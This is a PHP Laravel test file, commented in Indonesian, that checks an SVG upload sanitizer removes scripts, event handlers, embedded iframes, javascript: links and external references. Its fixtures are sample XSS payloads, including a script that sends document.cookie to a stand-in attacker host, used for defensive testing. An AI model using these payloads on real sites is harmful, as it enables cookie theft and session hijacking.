<?php

namespace Tests\Feature;

use App\Services\FileStorage;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\Storage;
use Illuminate\Validation\ValidationException;
use Tests\TestCase;

/**
 * SVG diizinkan untuk logo & gambar galeri, tetapi ia adalah XML yang dieksekusi browser.
 */
class SvgUploadSanitizingTest extends TestCase
{
    public static function test_scripts_and_inline_handlers_are_stripped(): void
    {
        $svg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10" onload="alert(1)">
              <script>fetch('http://penyerang.test/?c='+document.cookie)</script>
              <rect width="10" height="10" onclick="alert(2)" fill="currentColor"/>
            </svg>
            SVG;

        $clean = FileStorage::sanitizeSvg($svg);

        self::assertStringNotContainsString('<script', $clean);
        self::assertStringNotContainsString('alert(', $clean);
        self::assertStringNotContainsString('onload', $clean);
        self::assertStringNotContainsString('onclick', $clean);
        self::assertStringContainsString('<rect', $clean, 'Bentuk gambar ikut terhapus.');
    }

    public static function test_embedded_documents_and_external_references_are_removed(): void
    {
        $svg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
              <foreignObject width="100" height="100"><div xmlns="http://www.w3.org/1999/xhtml"><iframe src="http://penyerang.test"/></div></foreignObject>
              <use href="http://penyerang.test/vektor.svg#isinya"/>
              <a href="javascript:alert(3)"><text>klik</text></a>
              <image xlink:href="https://penyerang.test/pixel.png"/>
            </svg>
            SVG;

        $clean = FileStorage::sanitizeSvg($svg);

        self::assertStringNotContainsString('foreignObject', $clean);
        self::assertStringNotContainsString('iframe', $clean);
        self::assertStringNotContainsString('<use', $clean);
        self::assertStringNotContainsString('javascript:', $clean);
        self::assertStringNotContainsString('penyerang.test', $clean);
    }

    public static function test_an_ordinary_logo_survives_untouched(): void
    {
        $svg = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M0 0h24v24H0z" fill="#0B1533"/></svg>';

        $clean = FileStorage::sanitizeSvg($svg);

        self::assertStringContainsString('<path', $clean);
        self::assertStringContainsString('#0B1533', $clean);
        self::assertStringStartsWith('<?xml', $clean);
    }

    public function test_a_file_that_is_not_svg_is_rejected_instead_of_stored(): void
    {
        $this->expectException(ValidationException::class);

        FileStorage::sanitizeSvg('bukan svg sama sekali');
    }

    public function test_an_uploaded_logo_is_stored_without_its_scripts(): void
    {
        Storage::fake('public');

        $file = UploadedFile::fake()->createWithContent('logo.svg', <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 8 8" onload="alert(1)">
              <script>alert(2)</script>
              <circle cx="4" cy="4" r="4" fill="#0B1533"/>
            </svg>
            SVG);

        $path = FileStorage::store($file, 'settings', 'logo');

        $stored = Storage::disk('public')->get($path);

        self::assertStringNotContainsString('alert(', $stored);
        self::assertStringContainsString('<circle', $stored);
    }
}
